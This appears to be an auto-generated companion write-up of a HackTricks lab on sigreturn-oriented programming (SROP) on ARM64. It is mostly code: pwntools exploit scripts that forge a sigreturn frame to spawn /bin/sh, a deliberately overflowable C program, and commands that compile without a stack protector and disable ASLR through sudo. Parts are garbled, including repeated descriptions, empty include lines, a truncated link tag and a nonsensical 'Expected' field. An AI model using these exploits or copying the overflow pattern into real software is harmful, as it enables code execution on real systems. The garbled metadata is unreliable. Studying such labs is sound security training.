# SROP - ARM64

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F8741337A711681A`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/srop-sigreturn-oriented-programming/srop-arm64.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/srop-sigreturn-oriented-programming/srop-arm64.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

This example is creating the vulnerable binary and exploiting it. The binary reads into the stack and then calls sigreturn:

## Concept

This example is creating the vulnerable binary and exploiting it. The binary reads into the stack and then calls sigreturn:

## Objective

Reproduce the documented solution for SROP - ARM64 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Pwntools example
- Code
- Code (command 2)
- Exploit

## Tools

python, pwntools

## Phases

### analysis: Pwntools example

This example is creating the vulnerable binary and exploiting it. The binary reads into the stack and then calls sigreturn:

```python
from pwn import *

binsh = "/bin/sh"
context.clear()
context.arch = "arm64"

asm = ''
asm += 'sub sp, sp, 0x1000\n'
asm += shellcraft.read(constants.STDIN_FILENO, 'sp', 1024) #Read into the stack
asm += shellcraft.sigreturn() # Call sigreturn
asm += 'syscall: \n' #Easy symbol to use in the exploit
asm += shellcraft.syscall()
asm += 'binsh: .asciz "%s"' % binsh #To have the "/bin/sh" string in memory
binary = ELF.from_assembly(asm)

frame = SigreturnFrame()
frame.x8 = constants.SYS_execve
frame.x0 = binary.symbols['binsh']
frame.x1 = 0x00
frame.x2 = 0x00
frame.pc = binary.symbols['syscall']

p = process(binary.path)
p.send(bytes(frame))
p.interactive()
```

### analysis: Code

Compile it with:

```c
#include 
#include 
#include 

void do_stuff(int do_arg){
    if (do_arg == 1)
        __asm__("mov x8, 0x8b; svc 0;");
    return;
}

char* vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 0x1000); // <-- bof vulnerability

    return buffer;
}

char* gen_stack() {
    char use_stack[0x2000];
    strcpy(use_stack, "Hello, world!");
    char* b = vulnerable_function();
    return use_stack;
}

int main(int argc, char **argv) {
    char* b = gen_stack();
    do_stuff(2);
    return 0;
}
```

### analysis: Code (command 2)

Compile it with:

```bash
clang -o srop srop.c -fno-stack-protector
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space  # Disable ASLR
```

### exploitation: Exploit

In the section vdso it's possible to find a call to sigreturn in the offset 0x7b0: Therefore, if leaked, it's possible to use this address to access a sigreturn if the binary isn't loading it: For more info about vdso check: {% content-ref url="../ret2vdso.md" %} ret2vdso.md {% endcontent-ref %} And to bypass the address of /bin/sh you could create several env variables pointing to it, for more info: {% content-ref url="../../common-binary-protections-and-bypasses/aslr/" %} aslr {% endcontent-re

```python
from pwn import *

p = process('./srop')
elf = context.binary = ELF('./srop')
libc = ELF("/usr/lib/aarch64-linux-gnu/libc.so.6")
libc.address = 0x0000fffff7df0000 # ASLR disabled
binsh = next(libc.search(b"/bin/sh")) 

stack_offset = 72

sigreturn = 0x00000000004006e0 # Call to sig
svc_call = 0x00000000004006e4  # svc	#0x0

frame = SigreturnFrame()
frame.x8 = 0xdd            # syscall number for execve
frame.x0 = binsh
frame.x1 = 0x00             # NULL
frame.x2 = 0x00             # NULL
frame.pc = svc_call

payload = b'A' * stack_offset
payload += p64(sigreturn)
payload += bytes(frame)

p.sendline(payload)
p.interactive()
```

**Expected:** return in the offset 0x7b0: Therefore, if leaked, it's possible to use this address to access a sigreturn if the binary isn't loading it: For more info about vdso check: {% content-ref url=".

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/srop-sigreturn-oriented-programming/srop-arm64.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/srop-sigreturn-oriented-programming/srop-arm64.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
